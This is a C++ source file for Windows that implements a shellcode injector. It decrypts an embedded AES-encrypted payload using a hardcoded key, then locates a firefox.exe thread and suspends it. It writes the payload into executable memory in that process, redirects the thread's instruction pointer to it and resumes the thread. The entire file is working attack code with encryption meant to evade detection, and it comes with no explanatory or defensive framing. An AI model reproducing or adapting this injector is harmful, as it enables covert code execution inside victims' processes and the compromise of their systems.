#include <iostream>
#include <windows.h>
#include <tlhelp32.h>
#include <vector>

using namespace std;

unsigned char encrypted_shellcode[] =
"\xda\xa5\x44\xf9\xc2\xd5\x60\xbb\xfd\xe6\xff\xd6\x58\x4a\x78\xf3"
"\x46\x04\xbe\x42\x4c\x78\xfb\x6b\x96\x2a\x14\xba\x1c\xdd\xd8\xd5"
"\x4c\xf3\x2b\xa6\x83\x7c\xfb\xf5\x33\x37\x6f\x03\x54\xeb\xf1\x45"
"\xe6\x73\xfe\x5d\x6c\x6c\x86\x1e\x72\x85\x2e\xe5\x8f\x70\x9f\x70"
"\xe7\xe6\xa1\x0a\x9c\xf8\xb2\x34\x35\x43\x55\xb3\x0c\x26\x32\xa6"
"\xa8\x78\x8e\xb9\x1b\x22\xde\xd2\x91\x5b\xa9\xa8\x98\x43\xb3\x1a"
"\x52\x54\x68\x3f\xbc\x0f\x62\x55\x01\xcf\x20\xf1\x75\x5c\x16\x4e"
"\xc4\xc8\x17\x41\x71\xb3\x22\x00\x22\x9d\xc7\x35\xbb\xb8\x4c\x34"
"\xdf\x87\x6c\x32\x90\x28\xaa\x7d\xf2\x12\x0d\x4a\x2b\x62\x6e\x1c"
"\x86\x51\x59\x1f\xb6\x41\x2d\xeb\x33\x2e\xf6\x8b\xd3\x46\xdf\x3e"
"\x08\xfc\x97\x80\x42\xe0\xa5\xa6\x5a\x58\xac\x1e\x32\xa6\xee\x94"
"\x51\xd7\x00\x93\xa0\xa0\x4a\xb0\xd5\xbe\x49\x04\xe2\xee\xba\x94"
"\xe2\x44\xe7\xd5\xa9\xe1\x0e\x89\xca\xd6\x6e\xfc\xae\x0d\xce\x41"
"\xfc\xa9\xf6\xf8\x5d\x1c\x77\x79\x14\xcc\xfd\xa9\x32\x3a\x2d\x9f"
"\xbb\xd3\x11\xf2\xeb\xc1\x92\xd7\x35\x0c\x1b\xf4\x0d\x89\xe2\x77"
"\x11\x48\xd0\xbc\xc1\x42\x07\xca\x51\x26\x36\xde\xfd\xc5\x66\xd7"
"\xd0\x9c\xa2\xe7\xec\xa4\xa4\x97\x21\x33\x60\x75\x6e\x08\x57\xa6"
"\xeb\x50\x6b\x42\x8b\x92\xa5\x77\x01\xa2\x44\xd6\xcc\x4c\xdf\xea"
"\xe4\x6c\xef\xe5\xb3\x33\xea\xc1\xb6\x62\x9c\x5d\x1d\xca\xa4\xbe"
"\x4e\xa9\x0f\x0c\x11\x10\x1d\x66\x29\x87\xe0\x0e\x62\x4f\x2e\x3d"
"\xe4\x3c\x29\x7d\xa9\xb0\xbf\x29\x06\x81\xfe\x5c\xa1\x0f\x39\xe8"
"\x9f\xd1\x5b\xfd\x1a\xf5\xed\x9e\x3f\x3b\xb9\x1f\x3f\x85\x70\x33"
"\x4e\xdb\x84\x3f\x8b\x83\x26\x9a\x52\x07\x4f\xd2\x76\x53\xe4\xb1"
"\x1c\x2f\x6d\x49\xe1\x55\xd9\x1c\x41\x4b\x97\xe1\xc5\xa6\xf9\xdb"
"\x49\x9e\x8d\x04\xd9\xeb\x89\x6d\xb5\x43\x49\x96\xc1\x51\x76\x97"
"\xa8\xe8\x11\xfd\x6a\x3b\x88\x26\xaa\xc5\xa0\xab\x8f\x27\x3a\x40"
"\x0b\x80\x01\x44\x5c\x51\x97\xe7\x20\xf9\x1c\x93\xdd\xe1\xef\xf2"
"\x4f\x01\xf3\x96\x9f\x5a\x2b\xc0\x96\x52\xff\x2c\x02\x7f\x78\x63"
"\xf8\xc0\x4b\xd8\x64\xef\x06\xf6\xbe\xd4\x42\x3f\x3a\x65\x85\x26"
"\x42\x71\x03\xb9\x71\x7c\xdc\xd4\x38\x01\xde\x85\x7b\x1d\x33\xf7";

DWORD encrypted_len = sizeof(encrypted_shellcode) - 1;

// Function to obtain a PID from a name.
int getPIDbyProcName(const string& procName) {
    int pid = 0;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        return 0;
    }
    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);
    if (Process32FirstW(hSnap, &pe32) != FALSE) {
        wstring wideProcName(procName.begin(), procName.end());
        do {
            if (_wcsicmp(pe32.szExeFile, wideProcName.c_str()) == 0) {
                pid = pe32.th32ProcessID;
                break;
            }
        } while (Process32NextW(hSnap, &pe32) != FALSE);
    }

    CloseHandle(hSnap);
    return pid;
}

// Function to obtain a Handle to a Thread via a PID
HANDLE findThread(DWORD pid) {
    HANDLE hSnapshot;
    THREADENTRY32 tEntry;
    HANDLE hThread;
    hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    tEntry.dwSize = sizeof(tEntry);

    if (Thread32First(hSnapshot, &tEntry)) 
    {
        do {
            if (tEntry.th32OwnerProcessID == pid) {
                hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, tEntry.th32ThreadID);
                if (hThread == NULL) {
                    cerr << "Error: " << GetLastError();
                    return NULL;
                }
                // DEBUG
                cout << "Thread ID: " << tEntry.th32ThreadID << endl;
                
                return hThread;
            }
        } while (Thread32Next(hSnapshot, &tEntry));
    }
    return NULL;
}


// Function to obtain a Handle to a Process from a PID
HANDLE getHandleProcessByPID(DWORD pid) {
    HANDLE hSnapshot;
    PROCESSENTRY32 pEntry;
    hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    pEntry.dwSize = sizeof(pEntry);
    HANDLE hProcess = NULL;

    if (Process32First(hSnapshot, &pEntry)){
    
        do 
        {
            if (pEntry.th32ProcessID == pid)
            {
                hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pEntry.th32ProcessID);
                if (hProcess == NULL) {
                    cerr << "Error: " << GetLastError();
                    return NULL;
                }
                // DEBUG
                std::wcout << L"Process Handle Name: " << pEntry.szExeFile << std::endl;
                return hProcess;
            }
        } while (Process32Next(hSnapshot, &pEntry));
    }
}

CONTEXT threadContext(HANDLE hThread) {
    CONTEXT context;
    context.ContextFlags = CONTEXT_FULL;
    SuspendThread(hThread);
    GetThreadContext(hThread, &context);
    return context;
}

int main()
{
    std::vector<BYTE> buffer(encrypted_shellcode, encrypted_shellcode + encrypted_len);

    BYTE key[16] = { 'S','E','C','R','E','T','K','E','Y','1','2','3','4','5','6','7' };
    BYTE iv[16] = { 0 };

    HCRYPTPROV hProv = 0;
    HCRYPTKEY  hKey = 0;
    HCRYPTHASH hHash = 0;

    if (!CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
    {
        std::cerr << "CryptAcquireContext failed: " << GetLastError() << "\n";
        return 1;
    }

    if (!CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash))
    {
        std::cerr << "CryptCreateHash failed: " << GetLastError() << "\n";
        return 1;
    }

    if (!CryptHashData(hHash, key, sizeof(key), 0))
    {
        std::cerr << "CryptHashData failed: " << GetLastError() << "\n";
        return 1;
    }

    if (!CryptDeriveKey(hProv, CALG_AES_128, hHash, 0x00800000, &hKey)) // 0x00800000 = PLAINTEXTKEYBLOB
    {
        std::cerr << "CryptDeriveKey failed: " << GetLastError() << "\n";
        return 1;
    }

    if (!CryptSetKeyParam(hKey, KP_IV, iv, 0))
    {
        std::cerr << "CryptSetKeyParam(KP_IV) failed: " << GetLastError() << "\n";
        return 1;
    }

    // ────────────────────────────────────────────────
    //                DECRYPTION
    // ────────────────────────────────────────────────
    DWORD dataLen = (DWORD)buffer.size();
    DWORD bufLen = dataLen;

        if (!CryptDecrypt(hKey, 0, TRUE, 0, buffer.data(), &dataLen))
    {
        std::cerr << "CryptDecrypt failed: " << GetLastError() << "\n";
        return 1;
    }

    HANDLE hThread;
    CONTEXT context;
    int pid = 0;

    // Query Info Needed
    pid = getPIDbyProcName("firefox.exe");
    if (pid == 0) {
        cerr << "Failed to get PID" << endl;
        return 1;
    }
    // DEBUG
    cout << "PID: " << pid << endl;

    hThread = findThread(pid);
    if (hThread == NULL) {
        cerr << "Failed to get handle to thread: " << GetLastError();
        return 1;
    }

    context = threadContext(hThread);
    
    HANDLE hProc;
    hProc = getHandleProcessByPID(pid);
    if (hProc == NULL) {
        cerr << "Error Getin Proc Handle: " << GetLastError();
        return 1;
    }

    // Allocating memory
    
    LPVOID mSpace = VirtualAllocEx(hProc, NULL, dataLen, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (mSpace == NULL) {
        cerr << "Error Allocating Mem: " << GetLastError() << endl;
        return 1;
    }

    cout << "Allocated Memory Space: 0x" << mSpace << endl;

    if (WriteProcessMemory(hProc, mSpace, buffer.data(), dataLen, NULL) == 0) {
        cerr << "Error Writing memory: " << GetLastError() << endl;
        return 1;
    }


    // Change The Thread context and resume thread
    context.Rip = (DWORD_PTR)mSpace;
    if (!SetThreadContext(hThread, &context)) {
        cerr << "Error Setting Thread Context: " << GetLastError();
        return 1;
    }
    DWORD res;
    res = ResumeThread(hThread);

    if (res == (DWORD)-1) {
        cerr << "Resume Failed" << GetLastError();
        return 1;
    }
    CloseHandle(hProc);
    CloseHandle(hThread);
    return 0;
}
